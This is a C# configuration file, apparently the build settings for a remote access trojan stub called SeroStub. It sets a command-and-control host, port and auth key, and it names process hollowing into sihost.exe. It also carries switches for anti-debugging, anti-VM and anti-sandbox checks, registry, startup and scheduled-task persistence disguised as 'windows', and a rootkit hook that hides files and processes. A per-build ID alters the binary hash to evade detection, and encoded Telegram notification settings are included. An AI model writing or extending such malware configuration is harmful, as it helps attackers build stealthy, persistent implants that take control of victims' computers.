namespace SeroStub;

internal static class Config
{
    public static readonly string[] Hosts = new[] { "127.0.0.1" };
    public const int Port = 2727;
    public const bool UseMutex = true;
    public const string MutexName = "Global\\84b6285df88549fab143735cce70cca6";

    public const bool AntiDebug = false;
    public const bool AntiVM = false;
    public const bool AntiDetect = false;
    public const bool AntiSandbox = false;
    public const bool BlockCis = false;

    public const bool PersistRegistry = false;
    public const bool PersistStartup = false;
    public const bool PersistTask = false;
    public const string PersistName = "windows";

    public const bool AntiKill = false;
    public const bool EnableWatchdog = false;
    public const bool EnableHollowing = true;
    public const string HollowTarget = "sihost.exe";

    public const string AuthKey = "XbrUQWE1lZfTR4+Ho8LI73lW/1gjQiEq";
    public const string CertHash = "700A8415A26C242E4A77FC13CE862990AD2E754A988DB535291B7CCD1ACBB14C";

    // Unique per build — changes the compiled binary hash even with identical settings
    public const string BuildId = "13861c08a2474348a73c6bba976b3408";

    public const int ReconnectDelayMs = 5000;
    public const int HeartbeatIntervalMs = 3000;

    public const string ClientIdPrefix = "";

    // HiddenProcessName = install filename without extension = DLL prefix
    // The hook DLL reads its own filename as the prefix and hides everything starting with it.
    public const string HiddenProcessName = "windows";
    public const string HiddenFileName = "windows.exe";

    public const bool EnableRootkit = false;
    public static readonly byte[] HookDllBytes   = Array.Empty<byte>();
    public static readonly byte[] HookDllBytes32 = Array.Empty<byte>();

    // Telegram notification (SFC64-encoded — never stored as plaintext in binary)
    public const bool TelegramEnabled = false;
    public static readonly byte[] TelegramTokenSfc   = new byte[] {  };
    public static readonly byte[] TelegramChatId1Sfc = new byte[] {  };
    public static readonly byte[] TelegramChatId2Sfc = new byte[] {  };
    public static readonly byte[] TelegramSfcSeed    = new byte[] { 237, 153, 123, 225, 138, 250, 50, 7, 237, 114, 39, 191, 83, 230, 254, 26, 26, 164, 145, 170, 142, 87, 228, 120, 193, 224, 178, 140, 91, 219, 35, 90 };
}
